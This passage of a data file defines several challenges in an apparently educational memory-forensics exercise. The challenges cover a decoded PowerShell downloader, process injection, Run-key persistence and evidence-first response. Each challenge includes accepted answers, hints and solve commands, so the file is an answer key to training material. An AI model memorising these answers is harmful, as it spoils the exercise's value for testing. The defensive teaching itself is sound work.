      report: 'Command-and-control: the fake svchost.exe connected to {answer} every ~10 minutes from 04:11 UTC (09:41 IST).',
    },
    {
      id: 'IR-305', level: 'Medium', from: 'Divya Pillai (IR lead)', title: 'Decode the PowerShell',
      body: ['The powershell.exe command line contains a long base64 string. Decode it (read it, never run it).', 'From which host name did the script download its file?'],
      answer: { kind: 'text', placeholder: 'host name', accept: [DL_HOST],
        near: [{ answer: C2, says: 'That is the beacon address. The download came from a host name inside the decoded script.' }, { answer: 'taxfiling-update.example', says: 'Nearly: give the full host name, including the part before the first dot.' }] },
      hints: [`Find the line: grep powershell ${VOL}/windows.cmdline.txt`, 'Pull out just the long base64 run with grep -oE "[A-Za-z0-9+/=]{40,}" and pipe it to base64 -d.',
        `grep -oE "[A-Za-z0-9+/=]{40,}" ${VOL}/windows.cmdline.txt | base64 -d`],
      solve: `grep -oE "[A-Za-z0-9+/=]{40,}" ${VOL}/windows.cmdline.txt | base64 -d`,
      review: 'The script downloads svc.bin from that host, saves it as svchost.exe in AppData\\Microsoft\\Network and starts it. Here the attacker base64-encoded UTF-8 text and decoded it inside the script, so base64 -d gives readable text. If you meet PowerShell\'s -EncodedCommand (-enc) switch instead, the text is UTF-16LE, every other byte is zero, and you must decode it as UTF-16LE (CyberChef: From Base64, then Decode text UTF-16LE). Block the domain at DNS and the proxy.',
      report: 'The macro started PowerShell with a base64-hidden script that downloaded the fake svchost.exe from http://{answer}/k/svc.bin.',
    },
    {
      id: 'IR-306', level: 'Hard', from: 'Divya Pillai (IR lead)', title: 'Injected code',
      body: ['windows.malware.malfind lists memory regions that are private and both writable and executable: places where code may have been injected. Most hits in browsers and Teams are just-in-time compilers.', 'One hit holds a whole Windows program (it starts with the MZ header). Which PID?'],
      answer: { kind: 'text', placeholder: 'PID', accept: [String(INJ_PID)],
        near: [{ answer: '5032', says: 'That is an Edge renderer: JIT code with no MZ header, a common false positive. Find the hit whose Notes say MZ header.' }, { answer: String(FAKE_PID), says: 'The fake svchost is the injector, but malfind shows where code was injected INTO. Look at the Notes column.' }] },
      hints: ['Each hit begins with a line that starts with a PID; the hexdump follows. "4d 5a" is MZ, the start of every Windows .exe or .dll.', `grep "MZ header" ${VOL}/windows.malware.malfind.txt`],
      solve: `grep "MZ header" ${VOL}/windows.malware.malfind.txt`,
      review: 'RuntimeBroker.exe, PID 7012, started two seconds after the fake svchost and holds a full program in private RWX memory. Its file on disk is genuine (the hash matched), which is exactly why attackers inject: the process looks clean on disk and to anyone reading a process list. This is process injection (MITRE T1055), and it means cleaning the laptop by deleting one file is not enough: rebuild it.',
      report: 'Code injection: an executable (MZ header) was found in private PAGE_EXECUTE_READWRITE memory of RuntimeBroker.exe, PID {answer} (windows.malware.malfind).',
    },
    {
      id: 'IR-307', level: 'Hard', from: 'Joseph Mathew (IT)', title: 'Will it come back after a reboot?',
      body: ['Attackers usually make sure their program starts again at logon. Check the Run keys printed from the registry in memory (windows.registry.printkey_Run.txt).', 'What is the NAME of the value that starts the fake svchost?'],
      answer: { kind: 'text', placeholder: 'value name', accept: [RUN_VALUE],
        near: [{ answer: 'LedgerProTray', says: 'That starts the firm\'s accounting software tray icon from Program Files. Which value points into AppData?' }, { answer: 'OneDrive', says: 'OneDrive legitimately runs from the user\'s AppData\\Local. Look for the value whose data is the fake svchost path.' }, { answer: 'SecurityHealth', says: 'That is Windows Security\'s tray icon, under HKLM. Look in the user\'s hive.' }] },
      hints: ['The Name column is the value name; the Data column is the program it starts.', `grep -i "svchost" ${VOL}/windows.registry.printkey_Run.txt`],
      solve: `grep -i "svchost" ${VOL}/windows.registry.printkey_Run.txt`,
      review: 'NetworkHelperSvc in the user\'s HKCU Run key: a harmless-sounding name, written at 04:11:52 UTC, eleven seconds after the fake svchost started. Registry Run keys are MITRE T1547.001. Add the value name and path to the sweep across all laptops. Everything you found today (hash, path, domain, IP:port, Run value) goes into one IOC list for the other 59 machines.',
      report: 'Persistence: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run value "{answer}" starts the fake svchost.exe at every logon.',
    },
    {
      id: 'IR-308', level: 'Hard', from: 'Divya Pillai (IR lead)', title: 'The next laptop',
      body: ['Your IOC sweep finds the same beacon on a second laptop, VIA-LT-31, right now. Joseph asks what to do first.'],
      answer: { kind: 'choice', options: [
        { text: 'Shut it down immediately so the malware stops, then image the disk.', why: 'Powering off destroys the most volatile evidence: running processes, injected code, network connections and decoded scripts in RAM. RFC 3227 says do not shut down until collection is complete.' },
        { text: 'Keep it powered on; capture memory first with a trusted tool from the IR kit and record the hash in the custody log; then isolate it at the network (EDR isolation, not power-off); then image the disk.', right: true, why: 'This follows the order of volatility in RFC 3227: memory before disk, and containment that keeps the machine running. Tools from your own media avoid trusting programs on a compromised host.' },
        { text: 'Run a full antivirus scan and let it delete whatever it finds, then reboot.', why: 'The scan changes the disk and memory you need, deletion removes evidence, and the injected code may not be detected at all. The reboot then wipes memory.' },
        { text: 'Log in as administrator and run Task Manager and netstat on the laptop to look around first.', why: 'This trusts tools on a compromised machine, changes its state, and still leaves no preserved copy of memory to analyse. Capture first, analyse the copy.' },
      ] },
      hints: ['Which evidence disappears first when you power off?', 'RFC 3227, section 2.1: order of volatility.'],
      review: 'Exactly what Joseph did on the first laptop. Order of volatility (RFC 3227): registers and cache, then routing and ARP tables, process table, kernel statistics and memory, then temporary file systems, then disk. And from its "things to avoid": do not shut down before collection, do not trust programs on the system. Afterwards: reset the user\'s passwords (her session was exposed), rebuild both laptops from the gold image, and enable the Office macro and child-process blocking rules.',
      report: 'Response for further hosts: capture memory first (trusted tools, hash recorded), contain by EDR network isolation without powering off, then image the disk; rebuild affected laptops from the gold image and reset credentials.',
    },
  ],
  skills: [
    { label: 'Glossary: memory forensics', href: '#term-memory-forensics' },
    { label: 'Spot a C2 beacon by its timing (challenge)', href: '#c-cyber-beacon-detect' },
    { label: 'Base64 by hand (challenge)', href: '#c-cyber-base64-by-hand' },
    { label: 'Glossary: indicator of compromise', href: '#term-ioc' },
    { label: 'Glossary: incident response', href: '#term-incident-response' },
  ],
  debrief: [
    'Know what normal looks like. A short list of correct parents and paths for core Windows processes catches most masquerading in minutes.',
    'Memory showed what disk alone could not: a decoded script on a command line, closed beacon connections, and a program injected into a genuine process.',
    'Evidence came first: memory captured with trusted tools before isolation and before any clean-up, its hash recorded, analysis done on a copy. That is why the findings can be trusted.',
  ],
  refs: [
    { label: 'RFC 3227: Guidelines for Evidence Collection and Archiving (order of volatility)', url: 'https://www.rfc-editor.org/rfc/rfc3227' },
    { label: 'Volatility 3 documentation', url: 'https://volatility3.readthedocs.io/en/latest/' },
    { label: 'MITRE ATT&CK T1036.005: Match Legitimate Name or Location', url: 'https://attack.mitre.org/techniques/T1036/005/' },
    { label: 'MITRE ATT&CK T1055: Process Injection', url: 'https://attack.mitre.org/techniques/T1055/' },
    { label: 'MITRE ATT&CK T1547.001: Registry Run Keys / Startup Folder', url: 'https://attack.mitre.org/techniques/T1547/001/' },
    { label: 'Microsoft Learn: about_PowerShell_exe (-EncodedCommand uses UTF-16LE)', url: 'https://learn.microsoft.com/en-us/powershell/module/Microsoft.PowerShell.Core/About/about_PowerShell_exe' },
  ],
}
